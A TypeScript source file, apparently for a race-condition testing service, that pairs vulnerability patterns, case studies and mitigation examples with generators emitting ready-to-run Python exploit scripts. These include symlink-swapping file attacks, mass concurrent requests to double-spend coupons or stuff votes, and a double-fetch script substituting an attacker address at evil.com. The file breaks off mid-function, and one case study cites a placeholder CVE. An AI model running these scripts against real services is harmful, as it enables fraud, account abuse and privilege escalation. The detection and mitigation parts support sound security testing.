/**
 * Race Condition Fuzzer - TOCTOU Exploitation Tool
 * SECURITI Enterprise Security Audit Platform
 * Port: 3137
 * 
 * This service provides comprehensive race condition and TOCTOU vulnerability testing capabilities.
 */

import { serve } from "bun";

const PORT = 3137;

// ============================================================================
// Types and Interfaces
// ============================================================================

interface TOCTOUConfig {
  targetUrl?: string;
  checkOperation: string;
  useOperation: string;
  delayBetweenOps?: number;
  concurrentRequests?: number;
  raceWindowMs?: number;
}

interface WebRaceConfig {
  targetEndpoint: string;
  method: 'GET' | 'POST' | 'PUT' | 'DELETE' | 'PATCH';
  headers?: Record<string, string>;
  body?: Record<string, unknown>;
  concurrentRequests: number;
  requestDelayMs?: number;
  sessionCookie?: string;
  csrfToken?: string;
}

interface ConcurrentTestConfig {
  endpoints: Array<{
    url: string;
    method: string;
    body?: Record<string, unknown>;
    priority?: number;
  }>;
  concurrencyLevel: number;
  timingStrategy: 'simultaneous' | 'staggered' | 'random';
  staggerDelayMs?: number;
}

interface ExploitGenerateRequest {
  vulnerabilityType: 'toctou' | 'check-then-act' | 'double-fetch' | 'signal-race' | 'thread-safety' | 'web-race';
  targetLanguage: 'python' | 'javascript' | 'java' | 'c' | 'cpp' | 'go' | 'rust' | 'bash';
  targetSystem: string;
  customPayload?: string;
  complexity: 'basic' | 'intermediate' | 'advanced' | 'expert';
}

interface StaticAnalysisRequest {
  codeContent: string;
  language: string;
  analysisDepth: 'quick' | 'standard' | 'deep';
  includePatterns?: string[];
}

interface MitigationConfig {
  vulnerabilityType: string;
  context: 'web-application' | 'file-system' | 'database' | 'api' | 'operating-system';
  currentImplementation?: string;
  complianceFramework?: string[];
}

interface AssessmentRequest {
  targetScope: string;
  testTypes: string[];
  severityThreshold: 'low' | 'medium' | 'high' | 'critical';
  includeMitigations: boolean;
  generateReport: boolean;
}

interface RaceConditionResult {
  success: boolean;
  vulnerable: boolean;
  confidence: number;
  findings: Finding[];
  recommendations: string[];
  timestamp: string;
  executionTimeMs: number;
}

interface Finding {
  id: string;
  type: string;
  severity: 'info' | 'low' | 'medium' | 'high' | 'critical';
  description: string;
  location?: string;
  evidence?: string;
  remediation?: string;
}

// ============================================================================
// Vulnerability Pattern Library
// ============================================================================

const VULNERABILITY_PATTERNS = {
  toctou: [
    {
      id: 'TOCTOU-001',
      name: 'File Permission Check Before Access',
      category: 'File System',
      severity: 'high',
      description: 'Application checks file permissions before accessing, allowing window for symlink attack',
      pattern: /access\(.*\)\s*[\n\r]*\s*open\(/,
      example: `if (access(file, R_OK) == 0) {
  fd = open(file, O_RDONLY);
}`,
      mitigation: 'Use atomic operations or open file directly and handle permission errors'
    },
    {
      id: 'TOCTOU-002',
      name: 'Existence Check Before Write',
      category: 'File System',
      severity: 'critical',
      description: 'Checking if file exists before writing allows race to create symlink',
      pattern: /exists\(.*\)\s*[\n\r]*\s*writeFile\(|fs\.existsSync.*writeFile/,
      example: `if (!fs.existsSync(path)) {
  fs.writeFileSync(path, data);
}`,
      mitigation: 'Use exclusive create flags (O_CREAT | O_EXCL) or atomic write patterns'
    },
    {
      id: 'TOCTOU-003',
      name: 'Directory Traversal After Validation',
      category: 'Path Validation',
      severity: 'critical',
      description: 'Path validation followed by non-atomic path resolution',
      pattern: /isValidPath\(.*\)\s*[\n\r]*\s*(read|write|open)File/,
      mitigation: 'Use canonicalized paths throughout, validate after resolution'
    }
  ],
  webRace: [
    {
      id: 'WEB-RACE-001',
      name: 'CSRF Token Reuse',
      category: 'Session Management',
      severity: 'high',
      description: 'CSRF tokens that remain valid after form submission can enable token racing',
      pattern: /csrfToken.*session\[.*csrf.*\]/,
      example: `// Token not invalidated after use
if (req.session.csrfToken === req.body.csrf) {
  processForm(req.body);
}`,
      mitigation: 'Use single-use CSRF tokens or synchronizer token pattern with rotation'
    },
    {
      id: 'WEB-RACE-002',
      name: 'Coupon Double-Spend',
      category: 'E-Commerce',
      severity: 'critical',
      description: 'Race condition allowing same coupon to be used multiple times concurrently',
      pattern: /coupon.*redeem|applyDiscount.*coupon/i,
      example: `const coupon = await db.findCoupon(code);
if (coupon && !coupon.used) {
  // Race window here
  await coupon.markAsUsed();
  applyDiscount(coupon.value);
}`,
      mitigation: 'Use database-level atomic operations (UPDATE ... WHERE used = false)'
    },
    {
      id: 'WEB-RACE-003',
      name: 'Vote Manipulation',
      category: 'Voting Systems',
      severity: 'high',
      description: 'Concurrent requests can submit multiple votes before duplicate check completes',
      pattern: /hasVoted.*createVote|vote.*check.*insert/i,
      example: `const voted = await hasUserVoted(userId, pollId);
if (!voted) {
  // Multiple concurrent requests pass this check
  await createVote(userId, pollId, option);
}`,
      mitigation: 'Use unique constraints in database, implement optimistic locking'
    },
    {
      id: 'WEB-RACE-004',
      name: 'Balance Race Condition',
      category: 'Financial',
      severity: 'critical',
      description: 'Concurrent balance reads allow overdraft or double-withdrawal',
      pattern: /balance.*>=.*amount|getBalance.*withdraw/i,
      example: `const balance = await getBalance(accountId);
if (balance >= amount) {
  // Race: multiple withdrawals can pass
  await withdraw(accountId, amount);
}`,
      mitigation: 'Use database transactions with proper isolation levels (SERIALIZABLE)'
    },
    {
      id: 'WEB-RACE-005',
      name: 'Password Reset Token Race',
      category: 'Authentication',
      severity: 'high',
      description: 'Multiple password reset requests can invalidate each other\'s tokens',
      pattern: /resetToken.*generate.*save|passwordReset.*token/i,
      example: `const token = generateToken();
await user.update({ resetToken: token });
sendEmail(token); // Old token may be overwritten`,
      mitigation: 'Support multiple valid tokens or queue reset requests'
    }
  ],
  threadSafety: [
    {
      id: 'THREAD-001',
      name: 'Shared Mutable State',
      category: 'Concurrency',
      severity: 'high',
      description: 'Multiple threads accessing shared state without synchronization',
      pattern: /(static\s+).*=\s*(new|mutable)/,
      mitigation: 'Use thread-safe data structures or proper synchronization primitives'
    },
    {
      id: 'THREAD-002',
      name: 'Lazy Initialization Race',
      category: 'Initialization',
      severity: 'medium',
      description: 'Singleton or lazy initialization without double-checked locking',
      pattern: /if\s*\(\s*instance\s*==\s*null\s*\)/,
      mitigation: 'Use proper singleton patterns or language-specific initialization guarantees'
    }
  ],
  signalRace: [
    {
      id: 'SIGNAL-001',
      name: 'Signal Handler Data Race',
      category: 'Signal Handling',
      severity: 'high',
      description: 'Signal handler accessing non-atomic shared variables',
      pattern: /signal\(.*handler\)|sigaction/,
      mitigation: 'Only use async-signal-safe functions in signal handlers'
    }
  ]
};

// ============================================================================
// Case Studies Database
// ============================================================================

const CASE_STUDIES = [
  {
    id: 'case-001',
    title: 'CVE-2019-5464: GitLab Directory Traversal via TOCTOU',
    year: 2019,
    cve: 'CVE-2019-5464',
    severity: 'critical',
    category: 'TOCTOU',
    description: 'GitLab was vulnerable to a directory traversal attack due to a TOCTOU race condition in the file upload functionality. The application validated the file path but then used a different path for storage.',
    impact: 'Attackers could read arbitrary files on the server filesystem',
    rootCause: 'Path validation occurred separately from file operation',
    fix: 'Atomic path validation using secure temporary files',
    lessonsLearned: ['Always validate paths atomically', 'Use chroot/jail for file operations', 'Implement allowlists instead of blocklists']
  },
  {
    id: 'case-002',
    title: 'Bitcoin Exchange Double-Spend Race Condition',
    year: 2018,
    cve: null,
    severity: 'critical',
    category: 'Web Race',
    description: 'A cryptocurrency exchange suffered from a race condition where concurrent withdrawal requests could both succeed if processed simultaneously before balance update.',
    impact: '$8M+ in losses due to double-spending vulnerability',
    rootCause: 'Non-atomic balance check and update operations',
    fix: 'Database-level atomic decrements with proper locking',
    lessonsLearned: ['Financial operations must be atomic', 'Use database transactions', 'Implement audit trails for all financial ops']
  },
  {
    id: 'case-003',
    title: 'Cloud Storage Symlink Attack',
    year: 2020,
    cve: 'CVE-2020-XXXX',
    severity: 'critical',
    category: 'TOCTOU',
    description: 'A cloud storage provider allowed users to overwrite system files by exploiting a TOCTOU condition between file existence check and write operation.',
    impact: 'Complete system compromise through arbitrary file write',
    rootCause: 'Time-of-check-time-of-use gap in file upload handling',
    fix: 'Use O_CREAT|O_EXCL flags and validate ownership after open',
    lessonsLearned: ['Never trust pre-check results', 'Validate file identity after opening', 'Use secure temporary file creation']
  },
  {
    id: 'case-004',
    title: 'E-Commerce Coupon Race Attack',
    year: 2021,
    cve: null,
    severity: 'high',
    category: 'Web Race',
    description: 'An e-commerce platform had a race condition in their coupon redemption system. By sending multiple simultaneous requests, attackers could apply the same single-use coupon to multiple orders.',
    impact: 'Significant revenue loss from coupon abuse',
    rootCause: 'Non-atomic coupon validation and marking as used',
    fix: 'Database transaction with UPDATE...WHERE used=false LIMIT 1',
    lessonsLearned: ['Promotional systems need strong consistency', 'Rate limiting is not sufficient', 'Business logic requires ACID compliance']
  },
  {
    id: 'case-005',
    title: 'Authentication Session Fixation Race',
    year: 2019,
    cve: null,
    severity: 'high',
    category: 'Web Race',
    description: 'During login, a race condition allowed an attacker to hijack sessions by sending parallel login requests and capturing the session token before it was properly bound.',
    impact: 'Account takeover without credentials',
    rootCause: 'Session creation not atomic with authentication completion',
    fix: 'Atomic session creation with immediate binding to authenticated user',
    lessonsLearned: ['Authentication must be atomic', 'Regenerate session ID on auth state change', 'Implement session integrity checks']
  },
  {
    id: 'case-006',
    title: 'Container Escape via /proc Race',
    year: 2022,
    cve: 'CVE-2022-0847 (Dirty Pipe variant)',
    severity: 'critical',
    category: 'Kernel Race',
    description: 'A race condition in Linux kernel pipe buffer handling allowed unprivileged users to write to read-only files, enabling container escape.',
    impact: 'Container escape, privilege escalation to root',
    rootCause: 'Improper reference counting in anonymous pipe buffers',
    fix: 'Kernel patch fixing reference counting logic',
    lessonsLearned: ['Kernel code requires extreme care', 'Memory management races are dangerous', 'Defense in depth for container security']
  },
  {
    id: 'case-007',
    title: 'API Rate Limiter Bypass via Race',
    year: 2021,
    cve: null,
    severity: 'medium',
    category: 'Web Race',
    description: 'An API endpoint\'s rate limiter used Redis INCR with separate TTL setting, creating a window where concurrent requests could bypass limits.',
    impact: 'Rate limit bypass enabling brute force attacks',
    rootCause: 'Non-atomic increment and expiry operations',
    fix: 'Use Redis Lua scripts for atomic rate limiting',
    lessonsLearned: ['Distributed systems require distributed atomicity', 'Rate limiting must be exact-once', 'Consider sliding window algorithms']
  },
  {
    id: 'case-008',
    title: 'File Upload MIME Type Race',
    year: 2020,
    cve: null,
    severity: 'high',
    category: 'TOCTOU',
    description: 'A web application checked uploaded file MIME type before saving, but the race between check and save allowed swapping the file content.',
    impact: 'Malicious file upload bypassing security controls',
    rootCause: 'MIME check separated from file persistence',
    fix: 'Stream file to temp location, validate, then move atomically',
    lessonsLearned: ['Validate content at point of use', 'Never trust client-provided metadata', 'Use content-based detection']
  }
];

// ============================================================================
// Mitigation Strategies Database
// ============================================================================

const MITIGATION_STRATEGIES = {
  locking: {
    name: 'Proper Locking Mechanisms',
    description: 'Implement appropriate synchronization to prevent concurrent access issues',
    techniques: [
      { technique: 'Mutex Locks',适用范围: 'Thread-level synchronization', implementation: 'Use std::mutex, synchronized blocks, or equivalent' },
      { technique: 'Read-Write Locks', 适用范围: 'Read-heavy workloads', implementation: 'Allow concurrent readers, exclusive writers' },
      { technique: 'Distributed Locks', 适用范围: 'Microservices/distributed systems', implementation: 'Redis Redlock, ZooKeeper, etcd' },
      { technique: 'Database Locking', 适用范围: 'Database operations', implementation: 'SELECT FOR UPDATE, pessimistic locking' }
    ],
    codeExamples: {
      javascript: `// JavaScript/Node.js with async mutex
import { Mutex } from 'async-mutex';

const mutex = new Mutex();

async function safeOperation() {
  const release = await mutex.acquire();
  try {
    // Critical section - only one execution at a time
    const result = await performCriticalWork();
    return result;
  } finally {
    release();
  }
}`,
      python: `# Python with threading.Lock
import threading

lock = threading.Lock()

def safe_operation():
    with lock:
        # Critical section
        result = perform_critical_work()
        return result`,
      java: `// Java with synchronized block
public class SafeClass {
    private final Object lock = new Object();
    
    public void safeOperation() {
        synchronized (lock) {
            // Critical section
            performCriticalWork();
        }
    }
}`
    }
  },
  atomic: {
    name: 'Atomic Operations',
    description: 'Use atomic operations that cannot be interrupted mid-execution',
    techniques: [
      { technique: 'Compare-and-Swap (CAS)', 适用范围: 'Simple value updates', implementation: 'AtomicInteger.compareAndSet(), etc.' },
      { technique: 'Atomic SQL Operations', 适用范围: 'Database updates', implementation: 'UPDATE table SET x=x-1 WHERE x>0' },
      { technique: 'Redis Atomic Commands', 适用范围: 'Caching/counters', implementation: 'INCR, DECR, Lua scripts' },
      { technique: 'File Atomic Writes', 适用范围: 'File operations', implementation: 'Write to temp, rename atomically' }
    ],
    codeExamples: {
      javascript: `// Atomic database operation example
async function atomicWithdraw(accountId, amount) {
  // Single atomic operation - no race possible
  const result = await db.query(\`
    UPDATE accounts 
    SET balance = balance - $1 
    WHERE id = $2 AND balance >= $1
    RETURNING balance
  \`, [amount, accountId]);
  
  if (result.rows.length === 0) {
    throw new Error('Insufficient funds');
  }
  return result.rows[0].balance;
}`,
      python: `# Python atomic file write
import tempfile
import os

def atomic_write(path, content):
    """Atomically write content to file"""
    dir_name = os.path.dirname(path)
    with tempfile.NamedTemporaryFile(
        mode='w', 
        dir=dir_name, 
        delete=False
    ) as tmp:
        tmp.write(content)
        tmp_path = tmp.name
    
    # Atomic rename
    os.replace(tmp_path, path)`
    }
  },
  idempotent: {
    name: 'Idempotent Design Patterns',
    description: 'Design operations that produce the same result regardless of how many times executed',
    techniques: [
      { technique: 'Idempotency Keys', 适用范围: 'API operations', implementation: 'Unique key per request, deduplicate server-side' },
      { technique: 'Unique Constraints', 适用范围: 'Database writes', implementation: 'UNIQUE indexes prevent duplicates' },
      { technique: 'State Machines', 适用范围: 'Complex workflows', implementation: 'Transitions are deterministic regardless of retries' },
      { technique: 'Conditional Updates', 适用范围: 'CRUD operations', implementation: 'Only modify if precondition holds' }
    ],
    codeExamples: {
      javascript: `// Idempotent payment processing
async function processPayment(paymentId, amount) {
  // Check if already processed (idempotency)
  const existing = await db.query(
    'SELECT status FROM payments WHERE id = $1',
    [paymentId]
  );
  
  if (existing.rows.length > 0) {
    return existing.rows[0]; // Return existing result
  }
  
  // Process and store
  const result = await chargePayment(amount);
  await db.query(
    'INSERT INTO payments (id, amount, status) VALUES ($1, $2, $3)',
    [paymentId, amount, result.status]
  );
  return result;
}`
    }
  },
  optimistic: {
    name: 'Optimistic Concurrency Control',
    description: 'Assume conflicts are rare, detect and handle them when they occur',
    techniques: [
      { technique: 'Version Columns', 适用范围: 'Entity updates', implementation: 'Include version in WHERE clause' },
      { technique: 'Timestamp Checks', 适用范围: 'Temporal data', implementation: 'Compare last_modified timestamp' },
      { technique: 'ETag/If-Match', 适用范围: 'HTTP APIs', implementation: 'Standard HTTP conditional requests' },
      { technique: 'Checksum Validation', 适用范围: 'Data integrity', implementation: 'Verify hash before commit' }
    ],
    codeExamples: {
      javascript: `// Optimistic concurrency with version
async function updateWithOptimisticLock(id, newData, expectedVersion) {
  const result = await db.query(\`
    UPDATE items 
    SET data = $1, version = version + 1 
    WHERE id = $2 AND version = $3
    RETURNING version
  \`, [newData, id, expectedVersion]);
  
  if (result.rows.length === 0) {
    throw new ConflictError('Resource was modified by another process');
  }
  return result.rows[0];
}`,
      sql: `-- Optimistic locking in pure SQL
UPDATE accounts
SET balance = balance - 100, version = version + 1
WHERE account_id = 'ACC123' AND version = 5;

-- If affected rows = 0, conflict detected`
    }
  },
  transactions: {
    name: 'Database Transaction Isolation',
    description: 'Use appropriate transaction isolation levels to prevent race conditions',
    techniques: [
      { technique: 'READ COMMITTED', 适用范围: 'General purpose', implementation: 'Default in most databases, prevents dirty reads' },
      { technique: 'REPEATABLE READ', 适用范围: 'Reporting/analytics', implementation: 'Snapshot within transaction' },
      { technique: 'SERIALIZABLE', 适用范围: 'Critical financial ops', implementation: 'Full isolation, may impact performance' },
      { technique: 'Explicit Locking', 适用范围: 'Specific critical sections', implementation: 'SELECT FOR UPDATE, LOCK TABLE' }
    ],
    codeExamples: {
      sql: `-- Serializable transaction for financial transfer
BEGIN ISOLATION LEVEL SERIALIZABLE;

-- Both these reads see consistent snapshot
SELECT balance FROM accounts WHERE id = 'sender';
SELECT balance FROM accounts WHERE id = 'receiver';

-- These writes will be serialized
UPDATE accounts SET balance = balance - 100 WHERE id = 'sender';
UPDATE accounts SET balance = balance + 100 WHERE id = 'receiver';

COMMIT; -- Will fail if serialization conflict detected`
    }
  }
};

// ============================================================================
// Exploit Code Generators
// ============================================================================

function generateExploitCode(request: ExploitGenerateRequest): string {
  const generators: Record<string, (r: ExploitGenerateRequest) => string> = {
    python: generatePythonExploit,
    javascript: generateJavaScriptExploit,
    java: generateJavaExploit,
    c: generateCExploit,
    cpp: generateCppExploit,
    go: generateGoExploit,
    rust: generateRustExploit,
    bash: generateBashExploit
  };
  
  const generator = generators[request.targetLanguage] || generators.python;
  return generator(request);
}

function generatePythonExploit(request: ExploitGenerateRequest): string {
  const exploits: Record<string, string> = {
    'toctou': `#!/usr/bin/env python3
"""
TOCTOU Race Condition Exploit
Target: ${request.targetSystem || 'Generic File Operation'}
Generated by SECURITI Race Condition Fuzzer
"""

import os
import sys
import time
import threading
import subprocess
from pathlib import Path

class TOCTOUExploit:
    def __init__(self, target_path: str, payload_path: str):
        self.target_path = target_path
        self.payload_path = payload_path
        self.running = True
        self.success = False
    
    def _symlink_race(self):
        """Continuously swap symlink between legitimate and malicious targets"""
        legitimate = "/etc/passwd"  # Example legitimate check target
        while self.running:
            try:
                # Point to legitimate file during CHECK phase
                os.symlink(legitimate, self.target_path)
                time.sleep(0.00001)  # Tiny delay
                # Swap to payload during USE phase
                os.symlink(self.payload_path, self.target_path)
                time.sleep(0.00001)
            except OSError:
                pass
    
    def exploit(self, iterations: int = 1000):
        """Launch TOCTOU exploitation attempt"""
        print(f"[*] Starting TOCTOU race condition exploit")
        print(f"[*] Target: {self.target_path}")
        print(f"[*] Payload: {self.payload_path}")
        
        racer = threading.Thread(target=self._symlink_race, daemon=True)
        racer.start()
        
        for i in range(iterations):
            if self.success:
                break
            
            # Trigger the vulnerable operation
            try:
                subprocess.run([
                    "vulnerable_program", 
                    "--input", self.target_path
                ], timeout=1)
            except Exception:
                pass
        
        self.running = False
        racer.join(timeout=2)
        
        if self.success:
            print("[+] Exploit successful!")
        else:
            print("[-] Exploit completed, check results manually")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <target_path> <payload_path>")
        sys.exit(1)
    
    exploit = TOCTOUExploit(sys.argv[1], sys.argv[2])
    exploit.exploit()`,

    'web-race': `#!/usr/bin/env python3
"""
Web Race Condition Exploit
Target: ${request.targetSystem || 'Generic Web Endpoint'}
Generated by SECURITI Race Condition Fuzzer
"""

import asyncio
import aiohttp
import urllib.parse

class WebRaceExploit:
    def __init__(self, base_url: str, endpoint: str, concurrent: int = 50):
        self.base_url = base_url.rstrip('/')
        self.endpoint = endpoint
        self.concurrent = concurrent
        self.results = []
    
    async def _single_request(self, session: aiohttp.ClientSession, 
                               payload: dict, headers: dict) -> dict:
        """Send single request and capture response"""
        url = f"{self.base_url}{self.endpoint}"
        try:
            async with session.post(url, json=payload, headers=headers, 
                                     timeout=aiohttp.ClientTimeout(total=10)) as resp:
                return {
                    "status": resp.status,
                    "body": await resp.text(),
                    "success": resp.status in [200, 201, 204]
                }
        except Exception as e:
            return {"status": 0, "body": str(e), "success": False}
    
    async def launch_race(self, payload: dict, headers: dict = None) -> list:
        """Launch concurrent requests to trigger race condition"""
        print(f"[*] Launching {self.concurrent} concurrent requests")
        print(f"[*] Target: {self.base_url}{self.endpoint}")
        
        headers = headers or {}
        connector = aiohttp.TCPConnector(limit=self.concurrent * 2)
        
        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = [
                self._single_request(session, payload, headers)
                for _ in range(self.concurrent)
            ]
            self.results = await asyncio.gather(*tasks)
        
        successes = sum(1 for r in self.results if r["success"])
        print(f"[+] Completed: {len(self.results)} requests, {successes} successful")
        
        # Analyze for race condition indicators
        self._analyze_results()
        return self.results
    
    def _analyze_results(self):
        """Analyze responses for race condition evidence"""
        status_codes = [r["status"] for r in self.results]
        unique_statuses = set(status_codes)
        
        if len(unique_statuses) > 1:
            print(f"[!] Mixed response codes detected: {unique_statuses}")
            print("[!] Possible race condition - inconsistent behavior")
        
        # Check for duplicate resource creation indicators
        bodies = [r.get("body", "") for r in self.results]
        unique_bodies = set(bodies)
        
        if len(self.results) > len(unique_bodies):
            print("[!] Duplicate resources may have been created")

async def main():
    import argparse
    parser = argparse.ArgumentParser(description="Web Race Condition Exploit")
    parser.add_argument("--url", required=True, help="Target URL")
    parser.add_argument("--endpoint", required=True, help="Vulnerable endpoint")
    parser.add_argument("--concurrent", type=int, default=50, help="Concurrent requests")
    args = parser.parse_args()
    
    exploit = WebRaceExploit(args.url, args.endpoint, args.concurrent)
    
    # Example payload - customize based on target
    payload = {"action": "redeem", "code": "PROMO2024"}
    headers = {"Content-Type": "application/json"}
    
    await exploit.launch_race(payload, headers)

if __name__ == "__main__":
    asyncio.run(main())`,

    'check-then-act': `#!/usr/bin/env python3
"""
Check-Then-Act Race Condition Exploit
Target: ${request.targetSystem || 'Generic Application'}
Generated by SECURITI Race Condition Fuzzer
"""

import threading
import time
import requests

class CheckThenActExploit:
    """
    Exploits race conditions in check-then-act patterns.
    Common in: Coupon redemption, vote submission, balance checks
    """
    
    def __init__(self, target_url: str, num_threads: int = 20):
        self.target_url = target_url
        self.num_threads = num_threads
        self.success_count = 0
        self.lock = threading.Lock()
    
    def _exploit_thread(self, session_data: dict, payload: dict):
        """Single thread attempting to exploit the race"""
        try:
            # Phase 1: Get past any initial checks
            check_resp = requests.get(
                f"{self.target_url}/check",
                cookies=session_data,
                timeout=5
            )
            
            if check_resp.status_code != 200:
                return
            
            # Phase 2: Act immediately (race window)
            act_resp = requests.post(
                f"{self.target_url}/act",
                json=payload,
                cookies=session_data,
                timeout=5
            )
            
            if act_resp.status_code == 200:
                with self.lock:
                    self.success_count += 1
                    
        except Exception as e:
            pass
    
    def run(self, payload: dict, session_data: dict = None) -> int:
        """Launch multi-threaded exploitation"""
        print(f"[*] Launching {self.num_threads} threads")
        print(f"[*] Target: {self.target_url}")
        
        session_data = session_data or {}
        threads = []
        
        for i in range(self.num_threads):
            t = threading.Thread(
                target=self._exploit_thread,
                args=(session_data, payload)
            )
            threads.append(t)
            t.start()
        
        for t in threads:
            t.join(timeout=30)
        
        print(f"[+] Success count: {self.success_count}")
        
        if self.success_count > 1:
            print("[!!!] RACE CONDITION DETECTED - Multiple successes!")
        
        return self.success_count

# Usage example
if __name__ == "__main__":
    exploit = CheckThenActExploit("http://target.com/api", num_threads=50)
    
    # Customize based on target
    payload = {"coupon_code": "SINGLE_USE_123"}
    
    success_count = exploit.run(payload)`,

    'double-fetch': `#!/usr/bin/env python3
"""
Double-Fetch Race Condition Exploit
Target: ${request.targetSystem || 'Generic Web Application'}
Generated by SECURITI Race Condition Fuzzer

Double-fetch occurs when user input is fetched and validated once,
then fetched again for actual use, allowing modification between fetches.
"""

import asyncio
import aiohttp

class DoubleFetchExploit:
    def __init__(self, target_url: str):
        self.target_url = target_url
    
    async def _flip_value(self, session: aiohttp.ClientSession, 
                           storage_endpoint: str, 
                           good_value: str, bad_value: str,
                           duration: float):
        """Rapidly flip a value between good and bad"""
        start_time = asyncio.get_event_loop().time()
        
        while (asyncio.get_event_loop().time() - start_time) < duration:
            # Set to good value (for validation)
            await session.post(storage_endpoint, json={"value": good_value})
            await asyncio.sleep(0.0001)  # 0.1ms delay
            
            # Set to bad value (for usage)
            await session.post(storage_endpoint, json={"value": bad_value})
            await asyncio.sleep(0.0001)
    
    async def exploit(self, trigger_endpoint: str, 
                      storage_endpoint: str,
                      good_value: str, bad_value: str,
                      race_duration: float = 5.0):
        """
        Launch double-fetch exploitation
        
        The idea is to have the value be 'good' during validation
        but 'bad' during actual usage
        """
        print(f"[*] Starting double-fetch race exploit")
        print(f"[*] Target: {self.target_url}")
        
        connector = aiohttp.TCPConnector(limit=10)
        async with aiohttp.ClientSession(connector=connector) as session:
            # Start flipping values in background
            flip_task = asyncio.create_task(
                self._flip_value(session, storage_endpoint, 
                                good_value, bad_value, race_duration)
            )
            
            # Trigger the vulnerable operation repeatedly
            for i in range(100):
                try:
                    async with session.post(trigger_endpoint, 
                                            timeout=aiohttp.ClientTimeout(total=1)) as resp:
                        if resp.status == 200:
                            result = await resp.json()
                            if "error" not in result:
                                print(f"[+] Request {i}: Potential success!")
                                print(f"    Response: {result}")
                except asyncio.TimeoutError:
                    pass  # Timeout might indicate we hit the race
            
            await flip_task

async def main():
    exploit = DoubleFetchExploit("http://target.com")
    
    # Customize for your specific target
    await exploit.exploit(
        trigger_endpoint="/api/process",
        storage_endpoint="/api/user/profile",
        good_value="admin@legitimate.com",
        bad_value="admin+attacker@evil.com",
        race_duration=10.0
    )

if __name__ == "__main__":
    asyncio.run(main())`,

    'signal-race': `#!/usr/bin/env python3
"""
Signal Handler Race Condition Exploit (Demonstration)
Target: ${request.targetSystem || 'Linux/BSD System'}
Generated by SECURITI Race Condition Fuzzer

Note: Signal handler races typically require C/C++ code.
This Python script demonstrates triggering signal-based races.
"""

import os
import signal
import ctypes
import ctypes.util

class SignalRaceExploit:
    """
    Demonstrates exploitation of signal handler race conditions.
    Targets: Applications with unsafe signal handlers accessing shared state.
    """
    
    def __init__(self, pid: int):
        self.pid = pid
        self.libc = ctypes.CDLL(ctypes.util.find('c'), use_errno=True)
    
    def send_signal_burst(self, sig: int, count: int = 1000, interval_us: int = 100):
        """
        Send rapid burst of signals to trigger race in handler
        """
        print(f"[*] Sending {count}x signal {sig} to PID {self.pid}")
        print(f"[*] Interval: {interval_us} microseconds")
        
        for i in range(count):
            # Use kill() to send signal
            ret = self.libc.kill(ctypes.c_int(self.pid), ctypes.c_int(sig))
            if ret != 0:
                errno = ctypes.get_errno()
                if errno == 3:  # ESRCH - No such process
                    print(f"[-] Process {self.pid} not found")
                    break
            
            # Busy wait for precise timing
            # In production, use nanosleep or similar
            self._usleep(interval_us)
        
        print("[+] Signal burst complete")
    
    def _usleep(self, microseconds: int):
        """Microsecond sleep using libc"""
        self.libc.usleep(ctypes.c_ulong(microseconds))

# For actual signal handler exploitation, native code is required
# Below is a demonstration of a vulnerable pattern:

VULNERABLE_PATTERN_EXAMPLE = '''
// Vulnerable C Code - Signal Handler Race
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>

volatile sig_atomic_t got_signal = 0;
char *shared_buffer = NULL;  // UNSAFE: accessed by signal handler

void handler(int sig) {
    // DANGEROUS: Non-async-safe function calls
    free(shared_buffer);     // Not async-signal-safe!
    shared_buffer = malloc(1024);  // Not async-signal-safe!
    got_signal = 1;
}

int main() {
    struct sigaction sa;
    sa.sa_handler = handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGUSR1, &sa, NULL);
    
    shared_buffer = malloc(1024);
    
    while(1) {
        // Race: handler can free/realloc while we're using buffer
        printf("%s\\n", shared_buffer);  // Use-after-free potential!
        if (got_signal) {
            got_signal = 0;
        }
    }
    return 0;
}
'''

if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--pid", type=int, required=True, help="Target PID")
    parser.add_argument("--signal", type=int, default=10, help="Signal number (default SIGUSR1)")
    parser.add_argument("--count", type=int, default=1000)
    args = parser.parse_args()
    
    exploit = SignalRaceExploit(args.pid)
    exploit.send_signal_burst(args.signal, args.count)`,

    'thread-safety': `#!/usr/bin/env python3
"""
Thread Safety Violation Exploit
Target: ${request.targetSystem || 'Multi-threaded Application'}
Generated by SECURITI Race Condition Fuzzer
"""

import threading
import time
import random

class ThreadSafetyExploit:
    """
    Exploits thread safety violations in target applications.
    Focuses on: Shared mutable state, improper synchronization.
    """
    
    def __init__(self, num_threads: int = 100):
        self.num_threads = num_threads
        self.results = []
        self.lock = threading.Lock()
    
    def _reader_thread(self, shared_obj, iterations: int):
        """Reader thread - attempts to observe inconsistent state"""
        for _ in range(iterations):
            try:
                # Read multiple fields hoping to catch partial update
                state = {}
                for field in dir(shared_obj):
                    if not field.startswith('_'):
                        try:
                            state[field] = getattr(shared_obj, field)
                        except:
                            pass
                
                # Check for inconsistency
                with self.lock:
                    self.results.append(state)
                    
            except Exception:
                pass
    
    def _writer_thread(self, shared_obj, updates: list, iterations: int):
        """Writer thread - performs non-atomic updates"""
        for i in range(iterations):
            for update_fn in updates:
                try:
                    update_fn(shared_obj, i)
                except Exception:
                    pass
    
    def analyze_inconsistencies(self) -> list:
        """Look for inconsistent states in captured results"""
        inconsistencies = []
        
        for i, state in enumerate(self.results):
            # Add your domain-specific inconsistency checks here
            # Example: balance should always be non-negative
            if 'balance' in state and state['balance'] < 0:
                inconsistencies.append({
                    "index": i,
                    "issue": "Negative balance detected",
                    "state": state
                })
        
        return inconsistencies

# Example: Exploiting a hypothetical banking app's thread safety issue
class VulnerableBankAccount:
    """Example class with thread safety issues"""
    def __init__(self, initial_balance: float):
        self.balance = initial_balance  # No protection!
        self.owner = "original_owner"
    
    def deposit(self, amount: float):
        # NOT ATOMIC: Read-modify-write race
        old_balance = self.balance
        time.sleep(0.000001)  # Intentional delay to widen race window
        self.balance = old_balance + amount
    
    def withdraw(self, amount: float):
        # NOT ATOMIC: Check-then-act race
        if self.balance >= amount:
            time.sleep(0.000001)  # Race window
            self.balance -= amount
            return True
        return False

def demo_exploit():
    """Demonstrate thread safety exploitation"""
    account = VulnerableBankAccount(1000.0)
    exploit = ThreadSafetyExploit(num_threads=50)
    
    threads = []
    
    # Create reader threads
    for _ in range(10):
        t = threading.Thread(target=exploit._reader_thread, args=(account, 1000))
        threads.append(t)
    
    # Create writer threads (mixed deposits and withdrawals)
    for _ in range(20):
